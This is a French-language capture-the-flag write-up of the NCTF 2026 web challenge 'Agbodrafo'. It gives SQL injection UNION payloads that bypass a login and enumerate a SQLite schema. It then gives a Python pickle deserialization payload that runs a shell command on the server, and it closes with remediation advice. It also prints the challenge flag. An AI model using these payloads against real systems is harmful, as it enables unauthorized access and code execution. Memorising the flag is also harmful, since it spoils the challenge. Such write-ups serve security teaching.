---
title: "NCTF 2026 : Agbodrafo (SQLi + RCE pickle)"
description: "Devenir admin par injection SQL, puis exécuter du code par une désérialisation pickle."
date: 2026-11-30 10:50:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (SQLi + désérialisation) |
| **Flag** | `NCTF{c293bd1ec5912fe0dfcf548c}` |
| **Résolu par** | **5KY11D01** |

---

![Agbodrafo : aperçu](/assets/img/posts/nctf/nctf-agbodrafo-01-brief.svg){: .shadow .rounded-10 }


### Write-up d'Agbodrafo

Un portail « médical ». Objectif : atteindre le panneau admin et lire le flag. La résolution est une **chaîne** de deux failles : on devient admin via SQLi, puis on exécute du code via une désérialisation non sécurisée.

#### Étape 1 : SQLi UNION au login (base SQLite)

La requête ressemble à :

```sql
SELECT user_id, username, something, is_admin FROM users WHERE username = '<INPUT>' AND password = '...'
```

On injecte une **requête UNION** qui renvoie une ligne fabriquée avec `is_admin = 1`. En devinant 4 colonnes et leur rôle (`user_id=col1`, `username=col2`, `is_admin=col4`) :

```
username = ' UNION SELECT 1,'pwned',3,1-- -
```

Le `1` en 4e colonne force `is_admin = 1`. Comme la page **réaffiche le `username`** de la session, cette colonne sert aussi de **canal d'exfiltration** : on peut y mettre des sous-requêtes (`(SELECT ...)`) pour lire d'autres tables. Pour énumérer le schéma :

```
username = ' UNION SELECT name,2,3,4 FROM sqlite_master-- -
username = ' UNION SELECT group_concat(name),2,3,1 FROM pragma_table_info('users')-- -
```

#### Étape 2 : RCE par `pickle` (désérialisation non sécurisée)

Une fois admin, le dashboard accepte une « note » sérialisée en **pickle** (base64) : `/dashboard?note=<base64>`. Or `pickle.loads` **exécute du code** à la désérialisation (méthode `__reduce__`). On fabrique un objet malveillant :

```python
import pickle, base64, subprocess
class E:
    def __reduce__(self):
        return (subprocess.check_output, (['cat', '/flags/flag.txt'],))
print(base64.b64encode(pickle.dumps(E())).decode())
```

On envoie le base64 dans `note` ; à la désérialisation, le serveur exécute `cat /flags/flag.txt` et le résultat s'affiche, ce qui donne le flag.

#### La logique derrière le challenge

Le fil conducteur est la **chaîne d'exploitation** : une faille « moyenne » (devenir admin) débloque une surface réservée aux admins qui cache une faille « critique » (RCE). C'est le quotidien du pentest réel : rarement une seule faille, souvent un enchaînement. Pédagogiquement, le challenge fait toucher du doigt deux grands classiques : l'injection SQL (ici en mode UNION, où la réponse réfléchie sert de fenêtre d'exfiltration) et le danger de `pickle`, qui n'est **pas** un format de données mais un **programme sérialisé**.

#### Comment corriger

Pour la SQLi : **requêtes paramétrées** (`cur.execute("... WHERE username = ?", (u,))`), jamais de concaténation de chaînes. Pour la RCE : **ne jamais désérialiser avec `pickle` des données venant du client**. Utiliser un format de données inerte (JSON) ; si un objet complexe est nécessaire, signer les données (HMAC) ou utiliser un format sûr. Enfin, principe de moindre privilège : le process web ne devrait pas pouvoir lire `/flags/flag.txt`.


![Agbodrafo : exécution](/assets/img/posts/nctf/nctf-agbodrafo-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
